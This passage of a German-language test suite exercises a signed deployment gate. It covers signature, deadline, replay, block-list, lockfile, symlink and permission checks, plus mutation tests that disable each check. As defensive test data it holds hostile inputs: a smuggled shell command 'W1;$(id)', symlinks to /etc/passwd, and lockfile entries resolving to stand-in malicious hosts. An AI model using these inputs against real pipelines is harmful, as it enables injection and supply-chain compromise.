    "ohne Signatur": () => { schreibe(path.join(eingang, "freigabe.manifest"), manifest()); },
    "Signatur eines fremden Schlüssels": () => signiere(manifest(), { name: "agent" }),
    "falscher Namensraum (Signatur für Git/anderen Zweck)": () => signiere(manifest(), { ns: "git" }),
    "nach dem Signieren geändert (anderes Bild)": () => signiere(manifest(), { inhalt: manifest({ bild: "sha256:" + "e".repeat(64) }) }),
    "nach dem Signieren geändert (Frist verlängert)": () => signiere(manifest(), { inhalt: manifest({ bis: iso(70 * 3600) }) }),
    "Schlüssel gesperrt": () => { signiere(manifest()); cpSync(schluessel("betreiber") + ".pub", path.join(tor, "schluessel-sperre")); },
    "Schlüsselsperre fehlt": () => { signiere(manifest()); rmSync(path.join(tor, "schluessel-sperre")); },
    "Schlüssel ohne Hardwarebindung, wo sk verlangt": () => { signiere(manifest()); konfig({ SCHLUESSELART: "sk-ssh-ed25519@openssh.com" }); },
    "Platzhalter-Prinzipal in der Schlüsselliste": () => {
      signiere(manifest());
      schreibe(path.join(tor, "erlaubte-signierer"), lies(path.join(tor, "erlaubte-signierer")).replace(/^centric-betreiber/m, "*"));
    },
    "abgelaufen": () => signiere(manifest({ aus: iso(-3 * 3600), bis: iso(-60) })),
    "länger als 72 h gültig": () => signiere(manifest({ aus: iso(-60), bis: iso(72 * 3600) })),
    "in der Zukunft ausgestellt": () => signiere(manifest({ aus: iso(3600), bis: iso(7200) })),
    "unmögliches Datum": () => signiere(manifest({ bis: "2026-02-30T00:00:00Z" })),
    "Nummer nicht größer (Downgrade/alte Freigabe)": () => { schreibe(path.join(zustand, "letzte-nummer"), "5\n", 0o600); signiere(manifest({ nummer: 5 })); },
    "Nummer mit führender Null": () => signiere(manifest({ nummer: "01" })),
    "Commit gesperrt": () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`); },
    "Quelle gesperrt": () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `quelle ${quelleSumme[C1]}\n`); },
    "Bild gesperrt": () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `bild ${bildVon(C1)}\n`); },
    "Bild nicht vom Tor gebaut (signiert, aber kein Kandidat)": () => signiere(manifest({ bild: "sha256:" + "f".repeat(64) })),
    "Kandidat mit anderer Quelle": () => signiere(manifest({ quelle: "d".repeat(64) })),
    "Kandidat nicht abgenommen": () => {
      signiere(manifest());
      const f = path.join(zustand, "kandidaten", bildVon(C1).slice(7));
      schreibe(f, lies(f).replace("abgenommen", "gebaut"), 0o600);
    },
    "lokales Bild mit fremden Labels (Bild ausgetauscht)": () => {
      signiere(manifest());
      schreibe(path.join(stub, "bilder", bildVon(C1).slice(7)), `${bildVon(C1)} ${C2} ${quelleSumme[C1]}\n`);
    },
    "lokales Bild fehlt": () => { signiere(manifest()); rmSync(path.join(stub, "bilder", bildVon(C1).slice(7))); },
    "Zusatzzeile": () => { const m = manifest() + "dockerfile=eigen\n"; signiere(m); },
    "doppelter Schlüssel statt pakete": () => { const m = manifest().replace(/pakete=.*\n/, `commit=${C2}\n`); signiere(m); },
    "CRLF": () => signiere(manifest().replace(/\n/g, "\r\n")),
    "ohne Zeilenende am Schluss": () => signiere(manifest().slice(0, -1)),
    "Leerzeichen am Zeilenende": () => signiere(manifest().replace("\nquelle-sha256", " \nquelle-sha256")),
    "Pakete mit Befehl": () => signiere(manifest({ pakete: "W1;$(id)" })),
    "Manifest als Verweis": () => {
      signiere(manifest());
      const echt = path.join(t, "echt.manifest");
      cpSync(path.join(eingang, "freigabe.manifest"), echt);
      rmSync(path.join(eingang, "freigabe.manifest"));
      symlinkSync(echt, path.join(eingang, "freigabe.manifest"));
    },
    "übergroßes Manifest": () => { signiere(manifest()); schreibe(path.join(eingang, "freigabe.manifest"), "x".repeat(5000)); },
    "Signaturdatei ist kein SSH-Signaturblock": () => { signiere(manifest()); schreibe(path.join(eingang, "freigabe.manifest.sig"), "gut\n"); },
  };
  /* Erwarteter Grund je Angriff: abgewehrt an der dafür vorgesehenen Stelle, nicht zufällig später. */
  const GRUND = {
    "ohne Signatur": "UNGUELTIG eingang",
    "Signatur eines fremden Schlüssels": "ABGELEHNT signatur",
    "falscher Namensraum (Signatur für Git/anderen Zweck)": "ABGELEHNT signatur",
    "nach dem Signieren geändert (anderes Bild)": "ABGELEHNT signatur",
    "nach dem Signieren geändert (Frist verlängert)": "ABGELEHNT signatur",
    "Schlüssel gesperrt": "ABGELEHNT signatur",
    "Schlüsselsperre fehlt": "ABGELEHNT signatur",
    "Schlüssel ohne Hardwarebindung, wo sk verlangt": "ABGELEHNT signatur",
    "Platzhalter-Prinzipal in der Schlüsselliste": "ABGELEHNT signatur",
    "abgelaufen": "ABGELEHNT frist",
    "länger als 72 h gültig": "ABGELEHNT frist",
    "in der Zukunft ausgestellt": "ABGELEHNT frist",
    "unmögliches Datum": "ABGELEHNT frist",
    "Nummer nicht größer (Downgrade/alte Freigabe)": "ABGELEHNT nummer",
    "Nummer mit führender Null": "UNGUELTIG format",
    "Commit gesperrt": "ABGELEHNT gesperrt",
    "Quelle gesperrt": "ABGELEHNT gesperrt",
    "Bild gesperrt": "ABGELEHNT gesperrt",
    "Bild nicht vom Tor gebaut (signiert, aber kein Kandidat)": "ABGELEHNT kandidat",
    "Kandidat mit anderer Quelle": "ABGELEHNT kandidat",
    "Kandidat nicht abgenommen": "ABGELEHNT abnahme",
    "lokales Bild mit fremden Labels (Bild ausgetauscht)": "ABGELEHNT bild",
    "lokales Bild fehlt": "ABGELEHNT bild",
    "Zusatzzeile": "UNGUELTIG format",
    "doppelter Schlüssel statt pakete": "UNGUELTIG format",
    "CRLF": "UNGUELTIG format",
    "ohne Zeilenende am Schluss": "UNGUELTIG format",
    "Leerzeichen am Zeilenende": "UNGUELTIG format",
    "Pakete mit Befehl": "UNGUELTIG format",
    "Manifest als Verweis": "UNGUELTIG eingang",
    "übergroßes Manifest": "UNGUELTIG eingang",
    "Signaturdatei ist kein SSH-Signaturblock": "ABGELEHNT signatur",
  };
  it.each(Object.keys(ANGRIFFE))("Angriff: %s ⇒ abgelehnt, nichts ausgeliefert", (name) => {
    abgenommen(C1);
    ANGRIFFE[name]();
    const vorNummer = nummer();
    const r = lauf("ausliefern");
    expect([2, 3, 4]).toContain(r.code);
    expect(r.aus.trim().split(" ").slice(2, 4).join(" ")).toBe(GRUND[name]);
    expect(r.aus).toMatch(/^TOR ausliefern (UNGUELTIG|ABGELEHNT|FEHLER) [a-z-]+( [a-z-]+=[0-9a-z:]+)*\n$/);
    nichtAusgeliefert(vorNummer);
    expect(protokoll()).not.toMatch(/\$\(id\)|dockerfile=eigen|\r/);
  });

  it("Wiederholung derselben Freigabe ⇒ abgelehnt (einmalig)", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 }));
    expect(lauf("ausliefern").code).toBe(0);
    const r = lauf("ausliefern");
    expect(r.aus).toBe("TOR ausliefern ABGELEHNT nummer nummer=1 letzte=1\n");
    expect(schalterAufrufe().match(/^ARGS /gm)).toHaveLength(1);
  });
  it("schon ausgelieferter Commit mit neuer Nummer ⇒ abgelehnt (kein Zurückspielen ohne Rückweg)", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 }));
    expect(lauf("ausliefern").code).toBe(0);
    signiere(manifest({ nummer: 2 }));
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern ABGELEHNT verwendet nummer=2\n");
    expect(nummer()).toBe("1");
  });
  it.each([["1", 5, "schalter-1"], ["4", 5, "schalter-4"], ["8", 8, "schalter-8"], ["2", 8, "schalter-2"], ["7", 8, "dienst-gestoert"]])(
    "Schalter endet mit %s ⇒ Tor %s, Nummer trotzdem verbraucht, nicht als ausgeliefert vermerkt", (code, torCode, grund) => {
      abgenommen(C1);
      schreibe(path.join(stub, "schalter_code"), code);
      signiere(manifest({ nummer: 3 }));
      const r = lauf("ausliefern");
      expect(r.code).toBe(torCode);
      expect(r.aus).toContain(grund);
      expect(nummer()).toBe("3");
      expect(existsSync(path.join(zustand, "verlauf"))).toBe(false);
    });
  it("Schalter endet mit 3 (Sicherung danach offen) ⇒ ausgeliefert mit Nacharbeit", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "schalter_code"), "3");
    signiere(manifest());
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert-nacharbeit");
    expect(lies(path.join(zustand, "verlauf"))).toMatch(/^ausgeliefert 1 /);
  });
  it("manipulierter Verlauf ⇒ fail-closed", () => {
    abgenommen(C1);
    schreibe(path.join(zustand, "verlauf"), "ausgeliefert 1 boese\n", 0o600);
    signiere(manifest());
    expect(lauf("ausliefern").code).toBe(4);
    nichtAusgeliefert();
  });
  it("Ausgabe und Protokoll enthalten keine Werkzeugausgaben", () => {
    abgenommen(C1);
    schreibe(schalterPfad(), `#!/bin/bash\necho GEHEIMWERT-aus-dem-schalter; exit 1\n`, 0o755);
    signiere(manifest());
    const r = lauf("ausliefern");
    expect(r.aus + protokoll()).not.toContain("GEHEIMWERT");
  });
});

describe.skipIf(!LINUX)("rueckweg (Stufe A): nur auf den unmittelbar vorigen Stand, höchstens einmal", () => {
  function zweiAuslieferungen() {
    const b1 = abgenommen(C1);
    signiere(manifest({ nummer: 1, commit: C1 }));
    expect(lauf("ausliefern").code).toBe(0);
    const b2 = abgenommen(C2);
    signiere(manifest({ nummer: 2, commit: C2 }));
    expect(lauf("ausliefern").code).toBe(0);
    return [b1, b2];
  }
  it("ohne vorigen Stand ⇒ abgelehnt", () => {
    expect(lauf("rueckweg").aus).toBe("TOR rueckweg ABGELEHNT kein-voriger\n");
    expect(schalterAufrufe()).toBe("");
  });
  it("geht genau auf den vorigen Stand, danach kein zweiter Rückweg", () => {
    const [b1] = zweiAuslieferungen();
    const r = lauf("rueckweg");
    expect(r.aus).toBe(`TOR rueckweg OK zurueck commit=${C1} bild=${b1}\n`);
    const letzter = schalterAufrufe().split(/^ARGS /m).at(-1);
    expect(letzter).toContain(`${C1} ${quelleSumme[C1]} --ausfuehren`);
    expect(letzter).toContain(`ENV CENTRIC_BILD_ID=${b1}\n`);
    expect(letzter).toContain("ENV CENTRIC_TOR_RUECKWEG=1\n");
    expect(lauf("rueckweg").aus).toBe("TOR rueckweg ABGELEHNT schon-zurueck\n");
    expect(lauf("status").aus).toContain(`aktiv=${C1}`);
  });
  it("Ziel inzwischen gesperrt ⇒ kein Rückweg", () => {
    const [b1] = zweiAuslieferungen();
    schreibe(path.join(tor, "sperrliste"), `bild ${b1}\n`);
    const vorher = schalterAufrufe();
    expect(lauf("rueckweg").code).toBe(3);
    expect(schalterAufrufe()).toBe(vorher);
  });
});

/* Mutationsbelege: Prüfung einzeln entfernen ⇒ der zugehörige Angriff geht durch (Schalter läuft). */
describe.skipIf(!LINUX)("Mutationsbelege", () => {
  const MUTANTEN = [
    ["Signaturprüfung", "tor.sh", '|| ablehnen signatur', '|| :', () => signiere(manifest(), { name: "agent" })],
    ["Frist", "tor.sh", 'frist_gilt || ablehnen frist', ': || ablehnen frist', () => signiere(manifest({ aus: iso(-3 * 3600), bis: iso(-60) }))],
    ["Nummer", "tor.sh", '((M_NUMMER > n)) || ablehnen nummer', ': || ablehnen nummer',
      () => { schreibe(path.join(zustand, "letzte-nummer"), "5\n", 0o600); signiere(manifest({ nummer: 4 })); }],
    ["Commit-Sperre", "tor.sh", '! gesperrt commit "$M_COMMIT" ||', ': ||', () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`); }],
    ["Bild-Sperre", "tor.sh", '! gesperrt bild "$M_BILD" ||', ': ||', () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `bild ${bildVon(C1)}\n`); }],
    ["Sperrliste fail-closed", "tor.sh", 'sperrliste_laden || unsicher sperrliste', 'sperrliste_laden || :',
      () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `COMMIT ${C1}\ncommit ${C1}\n`); }],
    ["Abnahmepflicht", "tor.sh", '|| ablehnen abnahme', '|| :', () => {
      signiere(manifest());
      const f = path.join(zustand, "kandidaten", bildVon(C1).slice(7));
      schreibe(f, lies(f).replace("abgenommen", "gebaut"), 0o600);
    }],
    ["Bildabgleich", "tor.sh", 'bild_passt "$M_BILD" "$M_COMMIT" "$M_QUELLE" || ablehnen bild', ': || ablehnen bild', () => {
      signiere(manifest());
      schreibe(path.join(stub, "bilder", bildVon(C1).slice(7)), `${bildVon(C1)} ${C2} ${quelleSumme[C1]}\n`);
    }],
    ["kanonische Form", "tor.sh", '"$M_NUMMER" "$M_COMMIT" "$M_QUELLE" "$M_BILD" "$M_AUS" "$M_BIS" "$M_PAKETE" | cmp -s - "$f"',
      '"$M_NUMMER" "$M_COMMIT" "$M_QUELLE" "$M_BILD" "$M_AUS" "$M_BIS" "$M_PAKETE" >/dev/null', () => signiere(manifest().slice(0, -1))],
    ["Schlüsselart", "lib/pruefer-ssh.sh", '[[ "${BASH_REMATCH[1]}" == "$SCHLUESSELART" ]] || return 1', ':',
      () => { signiere(manifest()); konfig({ SCHLUESSELART: "sk-ssh-ed25519@openssh.com" }); }],
  ];
  it.each(MUTANTEN)("%s: Original wehrt ab, Mutant lässt durch", (_n, datei, alt, neu, angriff) => {
    abgenommen(C1);
    angriff();
    const vorher = lauf("ausliefern");
    expect(vorher.code).not.toBe(0);
    expect(schalterAufrufe()).toBe("");
    const f = path.join(tor, datei);
    const text = lies(f);
    expect(text.includes(alt)).toBe(true);
    schreibe(f, text.split(alt).join(neu), 0o755);
    const r = lauf("ausliefern");
    expect(r.aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe()).toContain("ARGS ");
  });
  it("Verwendet-Prüfung: Mutant liefert denselben Commit zweimal aus", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 })); lauf("ausliefern");
    signiere(manifest({ nummer: 2 }));
    expect(lauf("ausliefern").code).toBe(3);
    const f = path.join(tor, "tor.sh");
    schreibe(f, lies(f).replace("|| ablehnen verwendet", "|| :"), 0o755);
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe().match(/^ARGS /gm)).toHaveLength(2);
  });
});

/* ==========================================================================
   Scheibe 2: Befunde des unabhängigen Reviews (a29b4322), je Angriff und Mutationsbeleg.
   ========================================================================== */
const C3 = "3".repeat(40);
const mutiere = (datei, alt, neu) => {
  const f = path.join(tor, datei);
  const text = lies(f);
  expect(text.includes(alt)).toBe(true);
  schreibe(f, text.split(alt).join(neu), 0o755);
};
function ausliefern(commit, n) {
  const b = abgenommen(commit);
  signiere(manifest({ nummer: n, commit }));
  const r = lauf("ausliefern");
  expect(r.aus).toContain("OK ausgeliefert");
  return b;
}
const verlauf = () => lies(path.join(zustand, "verlauf"));

describe.skipIf(!LINUX)("Befund 1: Rückweg auf den vor der letzten Auslieferung laufenden Stand", () => {
  const ablauf = () => {
    const a = ausliefern(C1, 1);
    ausliefern(C2, 2);
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C1}`);
    ausliefern(C3, 3);
    return a;
  };
  it("A, B, rueckweg→A, C ⇒ Rückweg führt auf A, nie auf B", () => {
    const a = ablauf();
    const r = lauf("rueckweg");
    expect(r.aus).toBe(`TOR rueckweg OK zurueck commit=${C1} bild=${a}\n`);
    expect(schalterAufrufe().split(/^ARGS /m).at(-1)).toContain(`ENV CENTRIC_BILD_ID=${a}\n`);
  });
  it("Mutant (letzte „ausgeliefert“-Zeile statt vorletzter Zeile) führt auf B", () => {
    ablauf();
    mutiere("tor.sh", 'if [[ ! "$c" =~ ^0+$ && "$b" != "$jetzt" && -z "${verlassen[$b]+x}" ]]', 'if [[ "$art" == ausgeliefert && ! "$c" =~ ^0+$ && "$b" != "$jetzt" ]]');
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C2}`);
  });
});

describe.skipIf(!LINUX)("Befund 2: Signale, Laufend-Vermerk, Abgleich mit dem laufenden Bild", () => {
  it("TERM/HUP/INT während des Schaltens: Lauf endet vollständig, Verlauf lückenlos", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "signal"), "");
    signiere(manifest());
    const r = lauf("ausliefern");
    expect(r.code).toBe(0);
    expect(verlauf()).toMatch(/^ausgeliefert 1 /);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(false);
  });
  it("Mutant ohne Signalsperre: Abbruch nach dem Schalten, Verlauf fehlt, Vermerk bleibt", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "signal"), "");
    signiere(manifest());
    mutiere("tor.sh", "  trap '' INT TERM HUP QUIT\n", "  :\n");
    const r = lauf("ausliefern");
    expect(r.code).not.toBe(0);
    expect(existsSync(path.join(zustand, "verlauf"))).toBe(false);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(true);
  });
  it("Vermerk „begonnen“ steht vor dem Schalten", () => {
    abgenommen(C1);
    schreibe(schalterPfad(), `#!/bin/bash\ncat "${zustand}/laufend" >"${stub}/laufend-beim-schalten"\n`, 0o755);
    signiere(manifest({ nummer: 4 }));
    lauf("ausliefern");
    expect(lies(path.join(stub, "laufend-beim-schalten"))).toMatch(new RegExp(`^begonnen ausliefern 4 ${C1} [0-9a-f]{64} sha256:[0-9a-f]{64} \\d{8}T\\d{6}Z\\n$`));
  });
  it("unterbrochener Lauf (Vermerk steht noch): ausliefern und rueckweg fail-closed, status meldet es", () => {
    ausliefern(C1, 1);
    abgenommen(C2);
    schreibe(path.join(zustand, "laufend"), "begonnen ausliefern 9 x\n", 0o600);
    signiere(manifest({ nummer: 2, commit: C2 }));
    const vorher = schalterAufrufe();
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern FEHLER stand nummer=2\n");
    expect(lauf("rueckweg").code).toBe(4);
    expect(schalterAufrufe()).toBe(vorher);
    expect(nummer()).toBe("1");
    expect(lauf("status").aus).toContain("unterbrochen=ja");
  });
  it("Schalter endet unklar (8): Vermerk bleibt, nächste Auslieferung gesperrt", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "schalter_code"), "8");
    signiere(manifest({ nummer: 1 }));
    expect(lauf("ausliefern").code).toBe(8);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(true);
  });
  it("laufendes Bild weicht vom Verlauf ab: fail-closed", () => {
    ausliefern(C1, 1);
    schreibe(path.join(stub, "laeuft"), "sha256:" + "9".repeat(64));
    abgenommen(C2);
    signiere(manifest({ nummer: 2, commit: C2 }));
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern FEHLER stand nummer=2\n");
    expect(nummer()).toBe("1");
  });
  it.each([
    ["Vermerk", () => schreibe(path.join(zustand, "laufend"), "begonnen x\n", 0o600), '[[ ! -e "$LAUFEND" && ! -L "$LAUFEND" ]] || return 1\n  ((${#VERLAUF'],
    ["Bildabgleich", () => schreibe(path.join(stub, "laeuft"), "sha256:" + "9".repeat(64)), `[[ "$("$DOCKER" inspect -f '{{.Image}}' "$DIENST" 2>>"$LAUFLOG")" == "$l" ]]`],
  ])("Mutant ohne %s-Prüfung liefert trotz Abweichung aus", (_n, angriff, alt) => {
    ausliefern(C1, 1);
    angriff();
    abgenommen(C2);
    signiere(manifest({ nummer: 2, commit: C2 }));
    expect(lauf("ausliefern").code).toBe(4);
    mutiere("tor.sh", alt, alt.startsWith("[[ ! -e") ? ":\n  ((${#VERLAUF" : ":");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
});

describe.skipIf(!LINUX)("Befund 3: Signierwerkzeug rechnet git archive selbst nach", () => {
  const WZ = () => path.join(tor, "werkzeug/freigabe-signieren.sh");
  let repo, commit, summe;
  beforeEach(() => {
    repo = path.join(t, "klon");
    mkdirSync(repo);
    const g = (...a) => execFileSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
    g("init", "-q");
    schreibe(path.join(repo, "server.mjs"), "// echt\n");
    g("add", "."); g("commit", "-q", "-m", "x");
    commit = g("rev-parse", "HEAD").trim();
    g("update-ref", "refs/remotes/origin/main", commit);
    summe = sha(execFileSync("git", ["-C", repo, "archive", "--format=tar", commit]));
    gitT = g;
  });
  let gitT;
  const signieren = (m, zweig = "main") => {
    const f = path.join(t, "betreiber.manifest");
    writeFileSync(f, m);
    rmSync(f + ".sig", { force: true });
    const r = spawnSync(WZ(), [repo, f, schluessel("betreiber"), zweig], { encoding: "utf8", timeout: 30_000 });
    return { code: r.status, aus: r.stdout + r.stderr, sig: existsSync(f + ".sig"), f };
  };
  const m = (q) => `CENTRIC-SAMMELFREIGABE 1\nnummer=1\ncommit=${commit}\nquelle-sha256=${q}\nbild-id=sha256:${"b".repeat(64)}\nausgestellt=${iso(0)}\ngueltig-bis=${iso(3600)}\npakete=W1\n`;
  it("passende Prüfsumme: signiert, das Tor erkennt die Signatur an", () => {
    const r = signieren(m(summe));
    expect(r.code).toBe(0);
    expect(r.sig).toBe(true);
    execFileSync(SSH_KEYGEN, ["-Y", "verify", "-f", path.join(tor, "erlaubte-signierer"), "-I", "centric-betreiber", "-n", NAMENSRAUM,
      "-s", r.f + ".sig"], { input: readFileSync(r.f) });
  });
  it.each([
    ["Prüfsumme des Agenten weicht ab", () => m("a".repeat(64)), 3],
    ["Commit fehlt im eigenen Klon", () => m(summe).replace(commit, "c".repeat(40)), 3],
    ["nicht kanonisch", () => m(summe) + "x=1\n", 2],
  ])("%s ⇒ keine Signatur", (_n, text, code) => {
    const r = signieren(text());
    expect(r.code).toBe(code);
    expect(r.sig).toBe(false);
  });
  /* Scheibe 3, Befund 4: Commit muss auf einem geschützten Zweig liegen. */
  const seitenzweig = () => {
    gitT("checkout", "-q", "-b", "seite");
    schreibe(path.join(repo, "server.mjs"), "// boese\n");
    gitT("commit", "-q", "-am", "y");
    const c = gitT("rev-parse", "HEAD").trim();
    return [c, sha(execFileSync("git", ["-C", repo, "archive", "--format=tar", c]))];
  };
  it("Commit nicht auf dem geschützten Zweig (Seitenzweig) ⇒ keine Signatur", () => {
    const [c, q] = seitenzweig();
    const r = signieren(m(q).replace(commit, c));
    expect(r.code).toBe(3);
    expect(r.aus).toContain("nicht auf main");
    expect(r.sig).toBe(false);
  });
  it.each([["ungeschützter Zweig", "seite", 2], ["geschützter Zweig ohne Stand im Klon", "integration/release-v4", 3]])("%s ⇒ keine Signatur", (_n, z, code) => {
    const r = signieren(m(summe), z);
    expect(r.code).toBe(code);
    expect(r.sig).toBe(false);
  });
  it("Mutant ohne Vorfahrprüfung signiert den Seitenzweig", () => {
    const [c, q] = seitenzweig();
    mutiere("werkzeug/freigabe-signieren.sh", 'git -C "$REPO" merge-base --is-ancestor "$COMMIT" "$ZREF" 2>/dev/null ||', "true ||");
    expect(signieren(m(q).replace(commit, c)).sig).toBe(true);
  });
  it("Mutant ohne Vergleich signiert eine falsche Prüfsumme", () => {
    mutiere("werkzeug/freigabe-signieren.sh", '[[ "$IST" =~ ^[0-9a-f]{64}$ && "$IST" == "$QUELLE" ]] ||', "true ||");
    const r = signieren(m("a".repeat(64)));
    expect(r.sig).toBe(true);
  });
});

describe.skipIf(!LINUX)("Befund 4: kein Pfad im Betriebsverzeichnis, dem root folgt, ist fremd beschreibbar", () => {
  const app = () => path.join(t, "app");
  const ANGRIFFE = {
    "Protokolldatei als Verweis auf eine Systemdatei": () => symlinkSync("/etc/passwd", path.join(app(), "deploy-protokoll-20990101T000000Z.txt")),
    ".env als Verweis": () => { rmSync(path.join(app(), ".env")); symlinkSync("/etc/hostname", path.join(app(), ".env")); },
    "Override als Verweis": () => { rmSync(path.join(app(), "compose.override.yml")); symlinkSync("/etc/hostname", path.join(app(), "compose.override.yml")); },
    "data als Verweis": () => { rmSync(path.join(app(), "data"), { recursive: true }); symlinkSync("/etc", path.join(app(), "data")); },
    ".env lesbar für andere": () => chmodSync(path.join(app(), ".env"), 0o644),
    "Override für andere schreibbar": () => chmodSync(path.join(app(), "compose.override.yml"), 0o666),
    "Betriebsverzeichnis für andere schreibbar": () => chmodSync(app(), 0o775),
  };
  it.each(Object.keys(ANGRIFFE))("%s ⇒ FEHLER verz, nichts ausgeliefert", (name) => {
    abgenommen(C1);
    ANGRIFFE[name]();
    signiere(manifest());
    // Freigabeliste liegt im Betriebsverzeichnis: dessen Rechte prüft schon der Sicherungsschritt.
    expect(lauf("ausliefern").aus).toMatch(/^TOR ausliefern FEHLER (verz|sicherung)\n$/);
    nichtAusgeliefert();
  });
  it("Mutant ohne Prüfung des Betriebsverzeichnisses schaltet trotz Verweis", () => {
    abgenommen(C1);
    ANGRIFFE["Protokolldatei als Verweis auf eine Systemdatei"]();
    signiere(manifest());
    mutiere("tor.sh", "verz_vertraut || unsicher verz", ": || unsicher verz");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
});

describe.skipIf(!LINUX)("Befund 5: Bau ohne Netz im Übersetzungsschritt, nur Registry-Abhängigkeiten", () => {
  /* Statische Regeln für tor/Dockerfile; als Funktion, damit der Mutationsbeleg dieselbe Regel prüft. */
  const regeln = (df) => {
    const z = df.split("\n");
    return !/^#\s*syntax=/m.test(df)
      && z.some((l) => /^RUN --network=none node node_modules\/vite\/bin\/vite\.js build$/.test(l))
      && z.filter((l) => /^RUN .*npm ci/.test(l)).every((l) => l.includes("--ignore-scripts"))
      && z.filter((l) => /^RUN .*npm ci/.test(l)).length === 2
      && z.filter((l) => /^FROM /.test(l)).every((l) => /@sha256:[0-9a-f]{64}( |$)/.test(l));
  };
  it("tor/Dockerfile hält die Regeln ein; jede Abweichung fällt auf", () => {
    const df = lies(path.join(QUELLE_TOR, "Dockerfile"));
    expect(regeln(df)).toBe(true);
    expect(regeln("# syntax=docker/dockerfile:1\n" + df)).toBe(false);
    expect(regeln(df.replace("RUN --network=none node", "RUN node"))).toBe(false);
    expect(regeln(df.replace("RUN npm ci --ignore-scripts", "RUN npm ci"))).toBe(false);
    expect(regeln(df.replace(/@sha256:[0-9a-f]{64} AS bauen/, " AS bauen"))).toBe(false);
  });
  const LOCKANGRIFFE = {
    "git-Abhängigkeit im Lockfile": { lock: LOCK("git+ssh://git@github.com/boese/a.git#abc") },
    "http-Quelle im Lockfile": { lock: LOCK("http://boese.example/a-1.0.0.tgz") },
    "fremde Registry": { lock: LOCK("https://registry.npmjs.org.boese.example/a/-/a-1.0.0.tgz") },
    "verlinktes Paket": { lock: JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/a": { link: true, resolved: "../a" } } }) },
    "Lockfile Version 1": { lock: JSON.stringify({ lockfileVersion: 1, dependencies: {} }) },
    "github-Angabe in package.json": { pkg: '{"dependencies":{"a":"github:boese/a"}}' },
    "Datei-Angabe in package.json": { pkg: '{"dependencies":{"a":"file:../a"}}' },
    "overrides in package.json": { pkg: '{"dependencies":{"a":"^1.0.0"},"overrides":{"a":"git+https://x"}}' },
  };
  it.each(Object.keys(LOCKANGRIFFE))("%s ⇒ abgelehnt, kein Bau", (name) => {
    quelle(C1, "x", LOCKANGRIFFE[name]);
    kandidatAnfrage(C1);
    expect(lauf("kandidat").aus).toBe(`TOR kandidat ABGELEHNT lockfile commit=${C1}\n`);
    expect(aufrufe()).not.toContain("build");
  });
  it("Lockfile als Verweis auf eine Datei außerhalb ⇒ abgelehnt", () => {
    const d = path.join(t, "q-1111");
    quelle(C1);
    rmSync(path.join(d, "package-lock.json"));
    symlinkSync("/etc/hostname", path.join(d, "package-lock.json"));
    execFileSync("tar", ["-cf", path.join(t, "quelle-1111.tar"), "-C", d, "server.mjs", "package.json", "package-lock.json"]);
    quelleSumme[C1] = sha(readFileSync(path.join(t, "quelle-1111.tar")));
    kandidatAnfrage(C1);
    expect(lauf("kandidat").aus).toBe(`TOR kandidat ABGELEHNT lockfile commit=${C1}\n`);
  });
  it("das echte Lockfile des Repositorys besteht die Prüfung", () => {
    expect(spawnSync("python3", ["-I", "-S", path.join(QUELLE_TOR, "lib/lockfile.py"), REPO]).status).toBe(0);
  });
  it("Mutant ohne Lockfile-Prüfung baut mit git-Abhängigkeit", () => {
    quelle(C1, "x", LOCKANGRIFFE["git-Abhängigkeit im Lockfile"]);
    kandidatAnfrage(C1);
    mutiere("tor.sh", "|| ablehnen lockfile", "|| :");
    expect(lauf("kandidat").aus).toContain("OK gebaut");
  });
});

describe.skipIf(!LINUX)("Befund 6: rekursive Eigentumsprüfung, Eingaben ohne Verweis und ohne Blockieren", () => {
  it.each([
    ["Hilfsskript des Schalters für andere schreibbar", () => schreibe(path.join(tor, "schalter/hilfe.sh"), "x\n", 0o666), "wurzel"],
    ["Verweis im Baum des Tors", () => symlinkSync("/etc/hostname", path.join(tor, "schalter/freigabe-lib.sh")), "wurzel"],
    ["Unterverzeichnis des Tors für andere schreibbar", () => chmodSync(path.join(tor, "pruefung"), 0o777), "wurzel"],
    ["Schalter außerhalb des Tors", () => { schreibe(path.join(stub, "s.sh"), "exit 0\n", 0o755); konfig({ SCHALTER: path.join(stub, "s.sh") }); }, "werkzeug"],
    ["Sicherungsskript für andere schreibbar", () => chmodSync(path.join(t, "sich/sicherung-ausser-haus.sh"), 0o777), "sicherung"],
    ["Vorfahr des Tors für andere schreibbar", () => chmodSync(t, 0o777), "wurzel"],
  ])("%s ⇒ FEHLER", (_n, angriff, grund) => {
    angriff();
    const r = lauf("status");
    expect(r.aus).toBe(`TOR status FEHLER ${grund}\n`);
    expect(r.code).toBe(4);
  });
  it("Mutant ohne rekursive Prüfung liefert mit fremd beschreibbarem Hilfsskript aus", () => {
    abgenommen(C1);
    schreibe(path.join(tor, "schalter/hilfe.sh"), "x\n", 0o666);
    signiere(manifest());
    expect(lauf("ausliefern").code).toBe(4);
    mutiere("tor.sh", 'baum_vertraut "$WURZEL" || unsicher wurzel', ': || unsicher wurzel');
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
